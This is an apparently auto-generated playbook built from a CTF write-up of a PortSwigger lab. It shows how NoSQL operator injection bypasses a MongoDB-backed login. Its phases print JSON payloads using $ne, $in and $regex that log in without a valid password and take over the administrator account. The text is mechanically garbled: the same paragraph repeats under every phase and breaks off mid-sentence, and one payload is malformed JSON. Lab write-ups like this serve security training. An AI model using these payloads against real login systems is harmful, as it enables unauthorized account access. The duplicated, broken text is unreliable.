# Exploiting NoSQL operator injection to bypass authentication

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F725DD059C53041B`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/NoSQL-Injection/NoSQLi-2/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/NoSQL-Injection/NoSQLi-2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `authentication_bypass`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting NoSQL operator injection to bypass authentication! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting NoSQL operator injection to bypass authentication! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Exploiting NoSQL operator injection to bypass authentication and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

burpsuite

## Phases

### enumeration: Enumeration

Home page: In here, we can view some products. Login page: Let's try to login as user wiener normally: As expected, it redirected to the user's profile page. Burp Suite HTTP history: When we clicked the "Log In" button, it'll send a POST request to /login with parameter username and password in JSON format. NoSQL operator injection: NoSQL databases often use query operators, which provide ways to specify conditions that data must meet to be included in the query result. Examples of MongoDB query

Documented artifact:
{
    "username": "wiener",
    "password": "peter"
}

### enumeration: Enumeration (command 2)

Home page: In here, we can view some products. Login page: Let's try to login as user wiener normally: As expected, it redirected to the user's profile page. Burp Suite HTTP history: When we clicked the "Log In" button, it'll send a POST request to /login with parameter username and password in JSON format. NoSQL operator injection: NoSQL databases often use query operators, which provide ways to specify conditions that data must meet to be included in the query result. Examples of MongoDB query

Documented artifact:
{
    "username":{
        "$ne": "invalid"
    },
    "password": {"peter"}
}

### enumeration: Enumeration (command 3)

Home page: In here, we can view some products. Login page: Let's try to login as user wiener normally: As expected, it redirected to the user's profile page. Burp Suite HTTP history: When we clicked the "Log In" button, it'll send a POST request to /login with parameter username and password in JSON format. NoSQL operator injection: NoSQL databases often use query operators, which provide ways to specify conditions that data must meet to be included in the query result. Examples of MongoDB query

Documented artifact:
{
    "username":{
        "$ne": "invalid"
    },
    "password":{
        "$ne": "invalid"
    }
}

### exploitation: Exploitation

Let's try the same thing but with username administrator! Wait what? "Invalid username or password"? Maybe we can guess the administrator account's username with a guessable name via $in operator? Nope. We can also use regular expression (regex) to search through a pattern: Oh! We have a hit for user admindswdtg2i! Let's repeat the request in our current browser session! We successfully bypass the authentication and got the administrator account!

Documented artifact:
{
    "username": "administrator",
    "password":{
        "$ne": "foobar"
    }
}

### exploitation: Exploitation (command 2)

Let's try the same thing but with username administrator! Wait what? "Invalid username or password"? Maybe we can guess the administrator account's username with a guessable name via $in operator? Nope. We can also use regular expression (regex) to search through a pattern: Oh! We have a hit for user admindswdtg2i! Let's repeat the request in our current browser session! We successfully bypass the authentication and got the administrator account!

Documented artifact:
{
    "username":{
        "$in":[
            "admin",
            "administrator",
            "superadmin"
        ]
    },
    "password":{
        "$ne": "foobar"
    }
}

### exploitation: Exploitation (command 3)

Let's try the same thing but with username administrator! Wait what? "Invalid username or password"? Maybe we can guess the administrator account's username with a guessable name via $in operator? Nope. We can also use regular expression (regex) to search through a pattern: Oh! We have a hit for user admindswdtg2i! Let's repeat the request in our current browser session! We successfully bypass the authentication and got the administrator account!

Documented artifact:
{
    "username":{
        "$regex": "admin.*"
    },
    "password":{
        "$ne": "foobar"
    }
}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/NoSQL-Injection/NoSQLi-2/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/NoSQL-Injection/NoSQLi-2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
